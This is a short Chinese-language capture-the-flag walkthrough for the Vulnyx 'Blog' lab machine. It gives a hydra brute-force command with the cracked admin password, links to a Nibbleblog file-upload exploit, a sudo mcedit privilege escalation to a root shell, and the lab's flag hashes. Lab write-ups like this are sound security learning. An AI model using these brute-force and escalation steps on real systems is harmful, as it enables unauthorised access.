---
date: 2024-11-02T16:27:31+08:00
title : 'Vulnyx-Blog'
categories:
  - Target Machine
tags:
  - vulnyx
---

nmap,gobuster大法，无需wfuzz

首页的那个

```text
<pre>PING blog.nyx (127.0.1.1) 56(84) bytes of data.
64 bytes from blog.nyx (127.0.1.1): icmp_seq=1 ttl=64 time=0.011 ms

--- blog.nyx ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.011/0.011/0.011/0.000 ms
</pre>
```

是假的，因为不是127.0.0.1 ...

```text
https://github.com/RMed/ao_theme
https://github.com/dignajar/nibbleblog

https://www.exploit-db.com/exploits/38489
https://github.com/0xConstant/CVE-2015-6967

$ hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.31.119 http-post-form "/my_weblog/admin.php:username=admin&password=^PASS^:Incorrect" -V -f
[80][http-post-form] host: 192.168.31.119   login: admin   password: kisses

$ curl http://192.168.31.57
<pre>PING blog.nyx (127.0.1.1) 56(84) bytes of data.
64 bytes from blog.nyx (127.0.1.1): icmp_seq=1 ttl=64 time=0.011 ms

--- blog.nyx ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.011/0.011/0.011/0.000 ms
</pre>

admin@MiWiFi-RD04-srv:~$ cat user.txt
1385bbd4fcdb68d2cc5d5204f97d4a80

admin@MiWiFi-RD04-srv:~$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
Matching Defaults entries for admin on MiWiFi-RD04-srv:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User admin may run the following commands on MiWiFi-RD04-srv:
    (root) NOPASSWD: /usr/bin/mcedit
```

运行之后发现终端的交互性不够

```text
admin@MiWiFi-RD04-srv:~$ ssh-keygen
```

乱翻，点9 menu

再点击那个menu啥的

选这个 shell 的就 ok 了

```text
root@MiWiFi-RD04-srv:~# cat r0000000000000000000000000t.txt
6c24e7883470e2c1683df7672576a1f7
```
